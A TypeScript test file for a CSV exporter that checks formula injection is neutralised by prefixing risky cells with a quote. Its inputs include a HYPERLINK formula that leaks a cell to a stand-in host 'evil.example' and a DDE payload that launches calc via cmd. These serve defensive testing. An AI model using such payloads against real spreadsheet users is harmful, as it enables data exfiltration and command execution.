/**
 * Copyright (c) 2025-2026 ESSENTIAL SERVICES
 *
 * This source code is licensed under the Business Source License 1.1
 * found in the LICENSE.md file in the root directory of this source tree.
 */

import { describe, expect, test } from 'bun:test'
import { exportRecordsToCsv, exportToCsv } from './csv-exporter'

describe('exportRecordsToCsv — formula neutralisation', () => {
  test('prefixes a text cell starting with a formula character, inside the quotes', () => {
    const csv = exportRecordsToCsv(
      [{ name: '=HYPERLINK("https://evil.example/?"&A2,"Open")', email: 'm@example.com' }],
      ['name', 'email']
    )
    expect(csv).toBe(
      `name,email\n"'=HYPERLINK(""https://evil.example/?""&A2,""Open"")",m@example.com\n`
    )
  })

  test('prefixes every trigger character and leaves an ordinary string alone', () => {
    const csv = exportRecordsToCsv(
      [{ v: '+1' }, { v: '-1' }, { v: '@cmd' }, { v: '\tPadded' }, { v: 'Acme' }],
      ['v']
    )
    expect(csv).toBe("v\n'+1\n'-1\n'@cmd\n'\tPadded\nAcme\n")
  })

  test('writes a number cell as-is', () => {
    expect(exportRecordsToCsv([{ company: '=1+1', headcount: -5 }], ['company', 'headcount'])).toBe(
      "company,headcount\n'=1+1,-5\n"
    )
  })

  test('still emits the header alone for zero rows with known columns', () => {
    expect(exportRecordsToCsv([], ['id', 'name'])).toBe('id,name\n')
  })
})

describe('exportToCsv — formula neutralisation', () => {
  test('neutralises a formula cell on the delimiter in use', () => {
    expect(
      exportToCsv({ columns: ['a', 'b'], rows: [["=cmd|' /C calc'!A0", -5]], delimiter: ';' })
    ).toBe("a;b\n'=cmd|' /C calc'!A0;-5\n")
  })
})
